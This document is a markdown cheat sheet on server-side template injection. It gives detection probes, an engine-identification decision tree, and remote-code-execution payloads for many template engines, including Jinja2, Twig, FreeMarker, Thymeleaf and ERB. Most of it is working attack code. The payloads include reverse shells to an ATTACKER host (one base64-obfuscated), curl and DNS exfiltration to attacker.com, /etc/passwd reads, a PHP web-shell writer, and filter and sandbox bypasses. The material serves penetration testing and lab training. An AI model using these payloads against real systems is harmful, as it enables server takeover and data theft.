# Server-Side Template Injection

> Server-Side Template Injection (SSTI) occurs when user input is embedded into a server-side template in an unsafe way, allowing attackers to inject template directives. Depending on the template engine, this can lead to arbitrary code execution on the server. SSTI is often confused with client-side template injection (CSTI), but SSTI executes on the server and has significantly greater impact, including full remote code execution.

## Summary

* [Tools](#tools)
* [Methodology](#methodology)
  * [Detection](#detection)
  * [Identification](#identification)
* [Exploits](#exploits)
  * [Jinja2 (Python)](#jinja2-python)
  * [Mako (Python)](#mako-python)
  * [Tornado (Python)](#tornado-python)
  * [Twig (PHP)](#twig-php)
  * [Smarty (PHP)](#smarty-php)
  * [FreeMarker (Java)](#freemarker-java)
  * [Velocity (Java)](#velocity-java)
  * [Thymeleaf (Java/Spring)](#thymeleaf-javaspring)
  * [Pebble (Java)](#pebble-java)
  * [ERB (Ruby)](#erb-ruby)
  * [Slim (Ruby)](#slim-ruby)
  * [Handlebars (JavaScript)](#handlebars-javascript)
  * [Pug/Jade (JavaScript)](#pugjade-javascript)
  * [Nunjucks (JavaScript)](#nunjucks-javascript)
  * [EJS (JavaScript)](#ejs-javascript)
  * [Dot.js (JavaScript)](#dotjs-javascript)
  * [Golang Templates](#golang-templates)
* [Blind SSTI](#blind-ssti)
* [Filter Bypass Techniques](#filter-bypass-techniques)
* [Sandbox Escape](#sandbox-escape)
* [Labs](#labs)
* [References](#references)

## Tools

* [epinna/tplmap](https://github.com/epinna/tplmap) - Server-Side Template Injection and Code Injection Detection and Exploitation Tool
* [vladko312/SSTImap](https://github.com/vladko312/SSTImap) - Automatic SSTI detection tool with interactive interface (successor to tplmap)
* [Hackmanit/TInjA](https://github.com/Hackmanit/TInjA) - Template Injection Analyzer
* [Burp Suite Extension - J2EEScan](https://github.com/ilmila/J2EEScan) - Passive and active scanner for Java applications

## Methodology

### Detection

Inject mathematical expressions and special template syntax to determine if the application evaluates them:

```
# Universal probes
${7*7}
{{7*7}}
#{7*7}
<%= 7*7 %>
${7*'7'}
*{7*7}
@(7*7)

# Canary-based detection
{{1337}}
${1337}
<%= 1337 %>
#{1337}
```

If the response contains `49` instead of the literal string, the application is likely vulnerable.

### Identification

Use engine-specific syntax to determine which template engine is in use:

```
# Decision tree payloads
{{7*'7'}}
  → 7777777  = Jinja2 (Python)
  → 49       = Twig (PHP)
  → Error    = Neither

${7*7}
  → 49       = FreeMarker/Velocity/Thymeleaf (Java) or Mako (Python)

<%= 7*7 %>
  → 49       = ERB (Ruby) or EJS (JavaScript)

#{7*7}
  → 49       = Pebble (Java) or Slim (Ruby)

@(1+1)
  → 2        = Razor (.NET)

#set($x=7*7)${x}
  → 49       = Velocity (Java)
```

**Identification decision tree:**

```
${7*7} = 49?
├── Yes → {{7*7}} = 49?
│        ├── Yes → {{7*'7'}} = 7777777?
│        │        ├── Yes → Jinja2 or Nunjucks
│        │        └── No  → Twig
│        └── No  → FreeMarker, Velocity, or Mako
└── No  → <%= 7*7 %> = 49?
         ├── Yes → ERB or EJS
         └── No  → #{7*7} = 49?
                  ├── Yes → Pebble or Slim
                  └── No  → Unknown / Not vulnerable
```

## Exploits

### Jinja2 (Python)

Jinja2 is used by Flask, Django (optionally), Ansible, and many Python web frameworks.

**Basic detection:**

```python
{{7*7}}           # → 49
{{7*'7'}}         # → 7777777
{{config}}        # dump Flask config
{{config.items()}}
```

**Information disclosure:**

```python
# Flask config (may contain SECRET_KEY, database URIs)
{{config}}
{{config.items()}}
{{request.environ}}
{{self.__dict__}}

# Python version
{{[].__class__.__base__.__subclasses__()}}
```

**Read files:**

```python
{{ ''.__class__.__mro__[1].__subclasses__()[FIND_FILE_CLASS]('/etc/passwd').read() }}

# Using cycler (Jinja2 built-in)
{{ cycler.__init__.__globals__.os.popen('cat /etc/passwd').read() }}

# Using lipsum
{{ lipsum.__globals__["os"].popen("cat /etc/passwd").read() }}
```

**Remote Code Execution (RCE):**

```python
# Classic MRO chain to find os module
{{ ''.__class__.__mro__[1].__subclasses__()[INDEX_OF_POPEN]('id',shell=True,stdout=-1).communicate() }}

# Using config (Flask)
{{ config.__class__.__init__.__globals__['os'].popen('id').read() }}

# Using cycler
{{ cycler.__init__.__globals__.os.popen('id').read() }}

# Using joiner
{{ joiner.__init__.__globals__.os.popen('id').read() }}

# Using namespace
{{ namespace.__init__.__globals__.os.popen('id').read() }}

# Using lipsum
{{ lipsum.__globals__["os"].popen("id").read() }}
{{ lipsum.__globals__.__builtins__.__import__("os").popen("id").read() }}

# Using request
{{ request.application.__self__._get_data_for_json.__globals__.__builtins__.__import__('os').popen('id').read() }}

# Using url_for (Flask)
{{ url_for.__globals__['os'].popen('id').read() }}
{{ url_for.__globals__.__builtins__.__import__('os').popen('id').read() }}

# Reverse shell
{{ config.__class__.__init__.__globals__['os'].popen('bash -c "bash -i >& /dev/tcp/ATTACKER/PORT 0>&1"').read() }}
```

**Finding subprocess.Popen index:**

```python
# Enumerate to find the index of subprocess.Popen
{% for c in ''.__class__.__mro__[1].__subclasses__() %}
  {% if 'Popen' in c.__name__ %}
    {{ loop.index0 }}: {{ c }}
  {% endif %}
{% endfor %}
```

### Mako (Python)

```python
# Direct Python execution
${7*7}
<%import os;x=os.popen('id').read()%>${x}

# RCE
<%import os%>${os.popen("id").read()}

# File read
<%import os%>${os.popen("cat /etc/passwd").read()}

# Using __import__
${__import__("os").popen("id").read()}

# Reverse shell
<%import os%>${os.popen("bash -c 'bash -i >& /dev/tcp/ATTACKER/PORT 0>&1'")}
```

### Tornado (Python)

```python
# Detection
{{7*7}}

# Import module
{% import os %}{{ os.popen("id").read() }}

# Direct execution
{% import subprocess %}{{ subprocess.check_output("id", shell=True) }}
```

### Twig (PHP)

Twig is used by Symfony and many PHP frameworks.

**Detection:**

```twig
{{7*7}}           → 49
{{7*'7'}}         → 49 (not 7777777 — this distinguishes from Jinja2)
{{dump(app)}}     → dumps application object
```

**Information disclosure:**

```twig
{{app.request.server.all|join(',')}}
{{app.request.cookies.all|join(',')}}
{{'id'|filter('system')}}
{{_self.env.getExtension('Twig\Extension\CoreExtension')}}
```

**RCE (Twig 1.x):**

```twig
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
{{_self.env.registerUndefinedFilterCallback("system")}}{{_self.env.getFilter("id")}}
```

**RCE (Twig 2.x / 3.x):**

```twig
# Using filter
{{['id']|filter('system')}}
{{['cat /etc/passwd']|filter('exec')}}
{{['id']|filter('passthru')}}

# Using map
{{[0]|map('system', 'id')}}

# Using reduce
{{[0]|reduce('system', 'id')}}

# Using sort
{{['id', '']|sort('system')}}

# File read
{{'cat /etc/passwd'|filter('system')}}
{{'/etc/passwd'|file_get_contents}}
```

### Smarty (PHP)

```smarty
# Detection
{$smarty.version}
{7*7}

# RCE
{system('id')}
{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"<?php passthru($_GET['c']); ?>",self::clearConfig())}

# Using tags
{php}echo `id`;{/php}  (deprecated in Smarty 3, removed in 4)

# Using if
{if system('id')}{/if}
{if exec('id')}{/if}
{if passthru('id')}{/if}

# File read
{fetch file='/etc/passwd'}
{if readfile('/etc/passwd')}{/if}
```

### FreeMarker (Java)

FreeMarker is common in Java applications (Spring, Struts2).

**Detection:**

```freemarker
${7*7}         → 49
<#assign x=7*7>${x}  → 49
```

**RCE:**

```freemarker
# Using new() built-in (if allowed)
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}

# Using ObjectConstructor
<#assign ob="freemarker.template.utility.ObjectConstructor"?new()>
<#assign br=ob("java.io.BufferedReader", ob("java.io.InputStreamReader", ob("java.lang.ProcessBuilder", ["id"]).start().getInputStream()))>
${br.readLine()}

# Using JythonRuntime
<#assign jr="freemarker.template.utility.JythonRuntime"?new()>
<@jr>import os;os.system("id")</@jr>

# File read
<#assign is=object?api.class.getResourceAsStream("/etc/passwd")>
${is}

# Using api() (if api_builtin_enabled=true)
<#assign classloader=object?api.class.protectionDomain.classLoader>
<#assign url=classloader.getResource("META-INF/MANIFEST.MF")>
${url}
```

### Velocity (Java)

Apache Velocity is used in Apache Solr, Confluence, and many Java applications.

**Detection:**

```velocity
#set($x = 7 * 7)${x}    → 49
$class.inspect("java.lang.Runtime")
```

**RCE:**

```velocity
# Using Runtime
#set($runtime = $class.inspect("java.lang.Runtime").type)
#set($getRuntime = $runtime.getMethod("getRuntime", null))
#set($invoke = $getRuntime.invoke(null, null))
#set($exec = $invoke.exec("id"))
#set($inputStream = $exec.getInputStream())
#set($reader = $class.inspect("java.io.BufferedReader").type.getConstructor($class.inspect("java.io.Reader").type).newInstance($class.inspect("java.io.InputStreamReader").type.getConstructor($class.inspect("java.io.InputStream").type).newInstance($inputStream)))
$reader.readLine()

# Shorter via ClassTool
#set($e="")
#set($rt=$e.class.forName("java.lang.Runtime"))
#set($ex=$rt.getRuntime().exec("id"))
$ex.waitFor()
#set($out=$ex.getInputStream())
#foreach($i in [1..$out.available()])$chr.toChars($out.read())#end

# Using ProcessBuilder
#set($pb={"id"})
#set($process=$pb.getClass().forName("java.lang.ProcessBuilder").getDeclaredConstructors()[0].newInstance([$pb]))
#set($result=$process.start())
```

### Thymeleaf (Java/Spring)

Thymeleaf is the default template engine for Spring Boot.

**Detection:**

```
__${7*7}__       → 49
${T(java.lang.Math).random()}
```

**RCE via expression preprocessing (`__${...}__`):**

```java
// URL path-based injection (Spring MVC)
// If the controller returns user input as the view name:
__${T(java.lang.Runtime).getRuntime().exec("id")}__

// Using ProcessBuilder
__${new java.util.Scanner(T(java.lang.Runtime).getRuntime().exec("id").getInputStream()).useDelimiter("\\A").next()}__

// URL-encoded for path
GET /page/__$%7BT(java.lang.Runtime).getRuntime().exec('id')%7D__

// Spring Expression Language (SpEL)
${T(java.lang.Runtime).getRuntime().exec('id')}

// File read
${T(java.nio.file.Files).readAllLines(T(java.nio.file.Paths).get('/etc/passwd'))}

// Reverse shell
${T(java.lang.Runtime).getRuntime().exec('bash -c {echo,YmFzaCAtaSA+JiAvZGV2L3RjcC9BVFRBQ0tFUi9QT1JUIDA+JjE=}|{base64,-d}|{bash,-i}')}
```

**Fragment expression injection:**

```
// If input lands in th:replace or th:include
~{::__${payload}__}
```

### Pebble (Java)

```pebble
# Detection
{{ 7 * 7 }}       → 49

# Variable listing
{{ _context }}

# RCE
{% set cmd = 'id' %}
{% set bytes = (1).TYPE.forName('java.lang.Runtime').methods[6].invoke(null,null).exec(cmd).inputStream.readAllBytes() %}
{{ (1).TYPE.forName('java.lang.String').constructors[0].newInstance(bytes, 0, bytes.length) }}

# Shorter RCE
{{ beans.get("org.springframework.boot.autoconfigure.web.ServerProperties").toString() }}
```

### ERB (Ruby)

Embedded Ruby, used in Ruby on Rails and Sinatra.

```erb
# Detection
<%= 7*7 %>              → 49
<%= self %>              → main
<%= Dir.entries('/') %>  → directory listing

# RCE
<%= system("id") %>
<%= `id` %>
<%= IO.popen("id").read() %>
<%= exec("id") %>

# File read
<%= File.read("/etc/passwd") %>
<%= File.open("/etc/passwd").read() %>

# Reverse shell
<%= system("bash -c 'bash -i >& /dev/tcp/ATTACKER/PORT 0>&1'") %>

# Using Kernel
<%= Kernel.exec("id") %>
<%= Kernel.system("id") %>
```

### Slim (Ruby)

```slim
# Detection
#{7*7}       → 49

# RCE
#{system("id")}
#{`id`}
#{IO.popen("id").read}
```

### Handlebars (JavaScript)

```handlebars
# Detection
{{this}}
{{#with this}}{{.}}{{/with}}

# RCE (requires helpers or prototype pollution)
{{#with "s" as |string|}}
  {{#with "e"}}
    {{#with split as |conslist|}}
      {{this.pop}}
      {{this.push (lookup string.sub "constructor")}}
      {{this.pop}}
      {{#with string.split as |codelist|}}
        {{this.pop}}
        {{this.push "return require('child_process').execSync('id')"}}
        {{this.pop}}
        {{#each conslist}}
          {{#with (string.sub.apply 0 codelist)}}
            {{this}}
          {{/with}}
        {{/each}}
      {{/with}}
    {{/with}}
  {{/with}}
{{/with}}
```

### Pug/Jade (JavaScript)

```pug
# Detection (if input is rendered as Pug)
#{7*7}       → 49

# RCE
#{function(){localLoad=global.process.mainModule.constructor._load;sh=localLoad("child_process").execSync('id').toString();return sh}()}

# Shorter
-var x = root.process
-x = x.mainModule.require
-x = x('child_process')
= x.execSync('id')
```

### Nunjucks (JavaScript)

```nunjucks
# Detection
{{7*7}}              → 49
{{7*'7'}}            → 7777777 (like Jinja2)

# RCE
{{range.constructor("return global.process.mainModule.require('child_process').execSync('id')")()}}

# Using constructor
{{constructor.constructor("return this.process.mainModule.require('child_process').execSync('id').toString()")()}}
```

### EJS (JavaScript)

```ejs
# Detection
<%= 7*7 %>    → 49

# RCE via prototype pollution or direct injection
<%= global.process.mainModule.require('child_process').execSync('id').toString() %>

# In settings (if injectable)
# settings[view options][outputFunctionName] is injectable:
# value: x;process.mainModule.require('child_process').execSync('id')//
```

### Dot.js (JavaScript)

```
# Detection
{{=7*7}}     → 49

# RCE
{{= global.process.mainModule.require('child_process').execSync('id').toString() }}
```

### Golang Templates

Go's `text/template` and `html/template`:

```go
// Detection
{{.}}                     // dump current context
{{printf "%s" "test"}}    // → test

// Information disclosure
{{.}}                     // dump entire struct
{{.FieldName}}            // access specific field

// File read (if a function is registered)
{{readFile "/etc/passwd"}}

// html/template auto-escapes by default, but text/template does not
// Exploitation depends on custom functions registered with the template
```

## Blind SSTI

When output is not reflected, use time-based or OOB techniques:

```python
# Time-based (Jinja2)
{{ ''.__class__.__mro__[1].__subclasses__()[INDEX]('sleep 5',shell=True,stdout=-1).communicate() }}

# OOB via DNS (Jinja2)
{{ config.__class__.__init__.__globals__['os'].popen('nslookup $(whoami).attacker.com').read() }}

# OOB via HTTP (Jinja2)
{{ config.__class__.__init__.__globals__['os'].popen('curl http://attacker.com/$(id|base64)').read() }}

# Time-based (FreeMarker)
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("sleep 5")}

# OOB (Twig)
{{['curl http://attacker.com/']|filter('system')}}

# Time-based (ERB)
<%= system("sleep 5") %>

# OOB (ERB)
<%= `curl http://attacker.com/#{`id`.chomp}` %>
```

## Filter Bypass Techniques

```python
# Jinja2 — bypass dot (.) restriction
{{ config['__class__']['__init__']['__globals__']['os']['popen']('id')['read']() }}
{{ config|attr('__class__')|attr('__init__')|attr('__globals__')|attr('__getitem__')('os')|attr('popen')('id')|attr('read')() }}

# Jinja2 — bypass underscore (_) restriction
{{ ''['\x5f\x5fclass\x5f\x5f'] }}
{{ ''|attr('\x5f\x5fclass\x5f\x5f') }}
{{ ''|attr('__class__') }}
{% set a = request|attr("args")|attr("\x5f\x5fgetitem\x5f\x5f")("x") %}

# Jinja2 — bypass brackets []
{{ config|attr('__class__') }}
{{ config.__class__ }}  # dot notation if brackets blocked

# Jinja2 — bypass quotes
{% set chr = cycler.__init__.__globals__.__builtins__.chr %}
{{ cycler.__init__.__globals__.os.popen(chr(105)~chr(100)).read() }}
# 105='i', 100='d' → "id"

# Jinja2 — bypass using request object
{{ request.args.cmd }}  # pass payload as ?cmd=id
{{ request.headers['X-Cmd'] }}  # pass payload in custom header

# Jinja2 — string concatenation bypass
{{ ''.__class__.__mro__[1].__subclasses__() }}
{% set a='__cla' %}{% set b='ss__' %}{{ ''|attr(a~b) }}

# Jinja2 — bypass using set and loop
{% set chars = "abcdefghijklmnopqrstuvwxyz_" %}
{% for c in chars %}...{% endfor %}

# FreeMarker — bypass using ?api
${object?api.class.forName("java.lang.Runtime")}

# Twig — bypass using encoding
{{'id'|filter('\x73\x79\x73\x74\x65\x6d')}}
```

## Sandbox Escape

**Jinja2 sandbox escape:**

```python
# Jinja2 uses a SandboxedEnvironment that restricts access
# Escape by traversing the MRO to find allowed classes

# Step 1: Find all subclasses
{{ ''.__class__.__mro__[1].__subclasses__() }}

# Step 2: Find a useful class (e.g., subprocess.Popen, os._wrap_close, warnings.catch_warnings)
{% for c in ''.__class__.__mro__[1].__subclasses__() %}
  {% if c.__name__ == 'catch_warnings' %}
    {{ c.__init__.__globals__['__builtins__']['__import__']('os').popen('id').read() }}
  {% endif %}
{% endfor %}

# Step 3: Use class with __builtins__ access
{% for c in ''.__class__.__mro__[1].__subclasses__() %}
  {% if c.__name__ == '_wrap_close' %}
    {{ c.__init__.__globals__['popen']('id').read() }}
  {% endif %}
{% endfor %}
```

**FreeMarker sandbox escape:**

```freemarker
# If new() is restricted, use ObjectConstructor or JythonRuntime
# If api is enabled
${object?api.class.forName("java.lang.Runtime").getMethod("exec", object?api.class.forName("java.lang.String")).invoke(object?api.class.forName("java.lang.Runtime").getMethod("getRuntime").invoke(null), "id")}

# Using TemplateModel
<#assign classloader=object?api.class.protectionDomain.classLoader>
<#assign cls=classloader.loadClass("freemarker.template.utility.Execute")>
<#assign ex=cls.newInstance()>
${ex("id")}
```

**Thymeleaf/SpEL sandbox escape:**

```java
// Bypass SpringEL restrictions using reflection
${T(String).getClass().forName("java.lang.Runtime").getMethod("exec",T(String)).invoke(T(String).getClass().forName("java.lang.Runtime").getMethod("getRuntime").invoke(null),"id")}

// Using arrays
${T(java.util.Arrays).toString(T(java.lang.Runtime).getRuntime().exec("id").getInputStream().readAllBytes())}
```

## Labs

* [PortSwigger - Basic server-side template injection](https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-basic)
* [PortSwigger - Basic server-side template injection (code context)](https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-basic-code-context)
* [PortSwigger - Server-side template injection using documentation](https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-using-documentation)
* [PortSwigger - Server-side template injection in an unknown language with a documented exploit](https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-in-an-unknown-language-with-a-documented-exploit)
* [PortSwigger - Server-side template injection with information disclosure via user-supplied objects](https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-with-information-disclosure-via-user-supplied-objects)
* [PortSwigger - Server-side template injection in a sandboxed environment](https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-in-a-sandboxed-environment)
* [PortSwigger - Server-side template injection with a custom exploit](https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-with-a-custom-exploit)
* [PentesterLab - SSTI](https://pentesterlab.com/exercises/ssti)
* [HackTheBox - SSTI Challenges](https://www.hackthebox.com/)

## References

* [OWASP - Server-Side Template Injection](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/18-Testing_for_Server-side_Template_Injection)
* [PayloadsAllTheThings - Server Side Template Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection)
* [HackTricks - SSTI](https://book.hacktricks.xyz/pentesting-web/ssti-server-side-template-injection)
* [PortSwigger - Server-side template injection](https://portswigger.net/web-security/server-side-template-injection)
* [James Kettle — Server-Side Template Injection: RCE for the Modern Web App](https://portswigger.net/research/server-side-template-injection)
* [CWE-1336: Improper Neutralization of Special Elements Used in a Template Engine](https://cwe.mitre.org/data/definitions/1336.html)
